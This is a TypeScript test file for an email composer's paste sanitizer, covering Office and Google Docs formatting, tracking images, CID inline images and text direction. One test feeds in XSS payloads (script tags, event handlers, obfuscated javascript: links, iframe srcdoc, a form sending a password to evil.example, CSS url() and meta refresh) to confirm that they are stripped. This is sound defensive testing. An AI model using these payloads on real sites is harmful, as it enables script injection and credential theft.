// @vitest-environment jsdom
// SPDX-License-Identifier: AGPL-3.0-only
// P12.02 acceptance: sanitized paste and inline images by CID (docs/product/ux.md "Compose"; ADR-0004 integration
// constraints from the G-04 bake-off). Expected values come from those rules:
//   * Office / Google Docs formatting kept as elements (bold, italic), their CSS and classes gone;
//   * scripts, handlers, frames, forms, SVG, meta refresh and CSS url() never survive; javascript:/data: links become
//     plain text, http(s)/mailto links stay;
//   * remote images are dropped and never fetched; a pasted raster data: image becomes an inline part referenced by
//     cid:; an oversized one is refused; only referenced inline parts are sent, a missing one is reported;
//   * outgoing blocks without dir get dir="auto"; plain-text paste keeps every character but control characters.
import { afterEach, describe, expect, it, vi } from 'vitest';
import {
  MAX_INLINE_IMAGE_BYTES, cidReferences, inlineForSend, outgoingHtml, sanitizePaste, sanitizePlainPaste,
} from '../src/composer/paste';

const PNG = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=';
const cids = () => {
  let n = 0;
  return () => `p${++n}@towhom.invalid`;
};
const parse = (html: string) => new DOMParser().parseFromString(`<body>${html}</body>`, 'text/html').body;

afterEach(() => vi.restoreAllMocks());

describe('paste policy', () => {
  it('Word: bold kept as an element, Office CSS/classes/conditional comments gone', () => {
    const r = sanitizePaste('<html><head><style>p.MsoNormal{margin:0}</style></head><body><p class=MsoNormal style="color:#1F497D">Word paragraph '
      + '<b><span style="font-size:11pt">bold Şükrü</span></b><o:p></o:p></p></body></html>', cids());
    const body = parse(r.html);
    expect(body.textContent).toBe('Word paragraph bold Şükrü');
    expect(body.querySelector('b, strong')?.textContent).toBe('bold Şükrü');
    expect(r.html).not.toMatch(/style=|class=|Mso|o:p/);
  });

  it('Google Docs: the non-bold <b> wrapper is unwrapped; CSS bold/italic become strong/em', () => {
    const r = sanitizePaste('<b style="font-weight:normal;" id="docs-internal-guid-1"><p dir="ltr"><span style="font-weight:700">Docs heading</span></p>'
      + '<p dir="ltr"><span style="font-style:italic">italic body</span><span> and </span><a href="https://example.org/doc"><span>a link</span></a></p></b>', cids());
    const body = parse(r.html);
    expect(body.querySelector('strong')?.textContent).toBe('Docs heading');
    expect(body.querySelector('em')?.textContent).toBe('italic body');
    expect([...body.querySelectorAll('b, strong')].map((e) => e.textContent)).toEqual(['Docs heading']);
    expect(body.querySelector('a')?.getAttribute('href')).toBe('https://example.org/doc');
    expect(body.querySelector('p')?.getAttribute('dir')).toBe('ltr');
  });

  it('hostile HTML: no active or fetching content survives, text is kept', () => {
    const r = sanitizePaste('<p>Safe text</p><script>alert(1)</script><img src="x" onerror="alert(2)"><a href="javascript:alert(3)">js link</a>'
      + '<a href=" jav&#x09;ascript:alert(4)">tab link</a><a href="data:text/html,<script>1</script>">data link</a><a href="mailto:a@b.example">mail</a>'
      + '<iframe srcdoc="<script>alert(5)</script>"></iframe><svg onload="alert(6)"><circle r="1"/></svg>'
      + '<form action="https://evil.example/steal"><input name="pw" value="hunter2"><button>Send</button></form>'
      + '<p onclick="alert(7)" style="background:url(https://evil.example/css)">styled para</p><meta http-equiv="refresh" content="0;url=https://evil.example">', cids());
    const body = parse(r.html);
    expect(body.textContent).toBe('Safe textjs linktab linkdata linkmailstyled para');
    expect(r.html).not.toMatch(/script|onerror|onclick|onload|iframe|svg|form|input|hunter2|url\(|meta|javascript|data:/i);
    expect([...body.querySelectorAll('a')].map((a) => a.getAttribute('href'))).toEqual(['mailto:a@b.example']);
    expect(r.linksRemoved).toBe(3);
    expect(body.querySelector('img')).toBeNull();
  });

  it('tracking: remote images are dropped and never requested', () => {
    const fetchSpy = vi.spyOn(globalThis, 'fetch').mockRejectedValue(new Error('no network in paste'));
    const r = sanitizePaste('<p>Newsletter copy</p><img src="https://track.example/pixel" width="1" height="1">'
      + '<p><img src="//track.example/banner" alt="banner">after image</p><table background="https://track.example/t"><tr><td>cell text</td></tr></table>', cids());
    expect(parse(r.html).textContent).toBe('Newsletter copyafter imagecell text');
    expect(r.html).not.toMatch(/track\.example|<img|background/);
    expect(r.remoteDropped).toBe(2);
    expect(fetchSpy).not.toHaveBeenCalled();
  });

  it('a pasted raster image becomes an inline part by cid:; an oversized one is refused', () => {
    const r = sanitizePaste(`<p>Screenshot below</p><p><img src="${PNG}" alt="shot"></p>`, cids());
    expect(r.inlined).toBe(1);
    expect(r.inline).toEqual({ 'p1@towhom.invalid': PNG });
    expect(parse(r.html).querySelector('img')?.getAttribute('src')).toBe('cid:p1@towhom.invalid');
    const big = `data:image/png;base64,${'A'.repeat(MAX_INLINE_IMAGE_BYTES)}`;
    const refused = sanitizePaste(`<p>x</p><img src="${big}"><img src="data:image/svg+xml;base64,PHN2Zy8+">`, cids());
    expect(refused).toMatchObject({ inlined: 0, imagesRefused: 1, inline: {} });
    expect(refused.html).toBe('<p>x</p>');
  });
});

describe('inline images by CID', () => {
  it('only referenced parts are sent; references without a part are reported', () => {
    const html = '<p>a <img src="cid:logo@x"> b <img src="CID:logo@x"> <img src="cid:gone@x"> <img src="https://r.example/i"></p>';
    expect(cidReferences(html)).toEqual(['logo@x', 'gone@x']);
    expect(inlineForSend(html, { 'logo@x': PNG, 'deleted@x': PNG, toString: PNG })).toEqual({ parts: { 'logo@x': PNG }, missing: ['gone@x'] });
    expect(inlineForSend('<p>no images</p>', { 'logo@x': PNG })).toEqual({ parts: {}, missing: [] });
  });
});

describe('outgoing HTML and plain paste', () => {
  it('blocks without dir get dir="auto"; an explicit dir is kept', () => {
    const out = parse(outgoingHtml('<p>English</p><p dir="rtl">مرحبا</p><ul><li>שלום</li></ul><blockquote>q</blockquote>'));
    expect([...out.querySelectorAll('p, ul, li, blockquote')].map((e) => e.getAttribute('dir'))).toEqual(['auto', 'rtl', 'auto', 'auto', 'auto']);
  });
  it('plain paste keeps text, tabs and newlines (CRLF normalized), drops other control characters', () => {
    expect(sanitizePlainPaste('Merhaba\r\nıİ şğ\tok\u0000\u0007\u001b[31m\u0085 مرحبا\r')).toBe('Merhaba\nıİ şğ\tok[31m مرحبا\n');
    expect(sanitizePlainPaste('Literal <b>not bold</b> & <script>x</script>')).toBe('Literal <b>not bold</b> & <script>x</script>');
  });
});
